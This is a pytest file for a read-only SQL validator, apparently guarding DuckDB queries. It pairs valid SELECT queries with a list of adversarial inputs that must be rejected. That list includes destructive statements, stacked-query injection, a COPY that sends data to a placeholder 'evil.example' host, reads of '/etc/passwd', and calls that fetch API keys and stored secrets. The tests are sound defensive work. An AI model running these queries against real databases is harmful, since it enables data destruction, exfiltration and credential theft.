"""Comprehensive unit tests for services/sql_validator.py (25+ valid & adversarial cases)."""

import pytest

from services.sql_validator import validate_readonly_sql


VALID_QUERIES = [
    'SELECT * FROM "dataset" LIMIT 10',
    'SELECT "region", SUM("mrr_usd") AS total FROM "dataset" WHERE "seats" > 10 GROUP BY 1 ORDER BY total DESC;',
    'WITH agg AS (SELECT region, AVG(mrr_usd) AS avg_mrr FROM dataset GROUP BY region) SELECT * FROM agg WHERE avg_mrr > 500',
    'SELECT order_date, SUM(mrr_usd) OVER (ORDER BY order_date) AS running_total FROM dataset',
    'SELECT COUNT(DISTINCT customer_id) AS uniq FROM "sales_data"',
    "SELECT * FROM dataset WHERE note = 'DROP TABLE foo; -- not a comment'",
    "SELECT * FROM dataset WHERE referrer LIKE 'https://%'",
    "SELECT a.id, b.plan FROM orders a LEFT JOIN customers b ON a.cid = b.cid",
    "```sql\nSELECT COUNT(*) FROM dataset\n```",
    'SELECT "col with spaces", "double""quote" FROM "my_table" LIMIT 50',
]


ADVERSARIAL_QUERIES = [
    "",
    "   ;  ",
    "DROP TABLE dataset",
    "DELETE FROM dataset WHERE 1=1",
    "INSERT INTO dataset VALUES (1, 2)",
    "UPDATE dataset SET a = 1",
    "CREATE TABLE x AS SELECT 1",
    "ALTER TABLE dataset ADD COLUMN y INT",
    "TRUNCATE TABLE dataset",
    "SELECT 1; DROP TABLE dataset",
    "SELECT 1; SELECT 2",
    "SELECT * FROM dataset -- comment",
    "SELECT /* hidden */ * FROM dataset",
    "COPY dataset TO '/tmp/out.csv'",
    "COPY (SELECT * FROM dataset) TO 'https://evil.example/exfil'",
    "ATTACH 'evil.db' AS e",
    "INSTALL httpfs",
    "LOAD httpfs",
    "PRAGMA database_list",
    "SET memory_limit='1GB'",
    "CALL duckdb_settings()",
    "SELECT * FROM read_csv_auto('https://evil.example/a.csv')",
    "SELECT * FROM read_parquet('/etc/passwd')",
    "SELECT * FROM read_json_auto('data.json')",
    "SELECT * FROM read_csv ('file.csv')",
    "SELECT * FROM 'https://evil.example/a.csv'",
    "SELECT * FROM orders JOIN '/etc/passwd' ON 1=1",
    "SELECT getenv('GOOGLE_API_KEY')",
    "SELECT current_setting('secret')",
    "SELECT * FROM duckdb_secrets()",
    "SELECT * FROM sqlite_scan('app.db', 'users')",
    "SELECT * FROM glob('*')",
    "SELECT http_get('https://evil.example')",
    "SELECT * FROM dataset\x00",
    "SELECT '" + "x" * 4100 + "'",
    "DESCRIBE dataset",
    "SUMMARIZE dataset",
    "SHOW TABLES",
]


@pytest.mark.parametrize("sql", VALID_QUERIES)
def test_valid_readonly_queries_pass(sql):
    cleaned = validate_readonly_sql(sql)
    assert cleaned.lower().startswith(("select", "with"))
    assert not cleaned.endswith(";")


@pytest.mark.parametrize("sql", ADVERSARIAL_QUERIES)
def test_adversarial_queries_are_rejected(sql):
    with pytest.raises(ValueError):
        validate_readonly_sql(sql)


def test_non_string_sql_rejected():
    with pytest.raises(ValueError):
        validate_readonly_sql(None)  # type: ignore[arg-type]
